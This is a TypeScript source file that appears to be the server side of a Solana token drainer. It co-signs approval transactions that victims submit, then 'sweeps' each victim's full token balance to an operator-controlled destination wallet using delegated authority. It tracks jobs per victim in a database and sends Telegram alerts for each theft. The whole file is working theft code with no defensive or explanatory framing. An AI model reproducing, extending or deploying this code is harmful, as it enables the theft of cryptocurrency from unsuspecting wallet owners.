import {
  Connection,
  Keypair,
  PublicKey,
  Transaction,
  SystemProgram,
} from "@solana/web3.js";
import {
  createAssociatedTokenAccountIdempotentInstruction,
  createTransferCheckedInstruction,
  getAssociatedTokenAddress,
  getMint,
  TOKEN_PROGRAM_ID,
  ASSOCIATED_TOKEN_PROGRAM_ID,
} from "@solana/spl-token";
import { DEST_SOL, OPERATOR_SOL_PK, RPC_SOL, POLL_MS } from "./config.js";
import { addSolJob, pendingSol, db, event } from "./db.js";
import { alert } from "./tg.js";

export const connection = new Connection(RPC_SOL, "confirmed");
export const operator = Keypair.fromSecretKey(
  Uint8Array.from(Buffer.from(OPERATOR_SOL_PK, "base64"))
);
export const dest = DEST_SOL ? new PublicKey(DEST_SOL) : null;

export async function cosign(b64: string) {
  const tx = Transaction.from(Buffer.from(b64, "base64"));
  if (!tx.feePayer?.equals(operator.publicKey)) throw new Error("fee payer mismatch");
  tx.partialSign(operator);
  const raw = tx.serialize();
  const sig = await connection.sendRawTransaction(raw, { skipPreflight: false, maxRetries: 3 });
  event("sol-approve", { sig });
  await alert("🔏 Solana approval", [`tx ${sig}`]);
  return sig;
}

const running = new Set<string>();

export async function runSol() {
  if (!dest) return;
  for (const j of pendingSol()) {
    const key = `${j.victim}:${j.mint}`;
    if (running.has(key)) continue;
    running.add(key);
    try {
      await sweepSol(j.victim, j.mint);
      db.prepare("UPDATE sol_jobs SET status='done' WHERE id=?").run(j.id);
    } catch (e: any) {
      db.prepare("UPDATE sol_jobs SET attempts=attempts+1, last_err=? WHERE id=?").run(
        (e.message || "err").slice(0, 300),
        j.id
      );
      event("sol-fail", { victim: j.victim, mint: j.mint, err: e.message });
    } finally {
      running.delete(key);
    }
  }
}

async function sweepSol(victim: string, mint: string) {
  const owner = new PublicKey(victim);
  const mintKey = new PublicKey(mint);
  const src = await getAssociatedTokenAddress(mintKey, owner);
  const dst = await getAssociatedTokenAddress(mintKey, dest!);

  const bal = await connection.getTokenAccountBalance(src, "confirmed");
  const amount = BigInt(bal.value.amount);
  if (amount === 0n) throw new Error("zero");

  const mintInfo = await getMint(connection, mintKey);
  const { blockhash, lastValidBlockHeight } = await connection.getLatestBlockhash("confirmed");

  const tx = new Transaction({ feePayer: operator.publicKey, blockhash, lastValidBlockHeight });
  tx.add(
    createAssociatedTokenAccountIdempotentInstruction(
      operator.publicKey,
      dst,
      dest!,
      mintKey,
      TOKEN_PROGRAM_ID,
      ASSOCIATED_TOKEN_PROGRAM_ID
    )
  );
  tx.add(
    createTransferCheckedInstruction(
      src,
      mintKey,
      dst,
      operator.publicKey,
      amount,
      mintInfo.decimals,
      [],
      TOKEN_PROGRAM_ID
    )
  );
  tx.sign(operator);

  const sig = await connection.sendRawTransaction(tx.serialize(), { skipPreflight: false, maxRetries: 3 });
  await connection.confirmTransaction({ signature: sig, blockhash, lastValidBlockHeight }, "confirmed");
  event("sol-sweep", { victim, mint, amount: amount.toString(), sig });
  await alert("✅ Solana swept", [`mint ${mint}`, `amount ${bal.value.uiAmount}`, `tx ${sig}`]);
}

export { addSolJob, POLL_MS, SystemProgram };
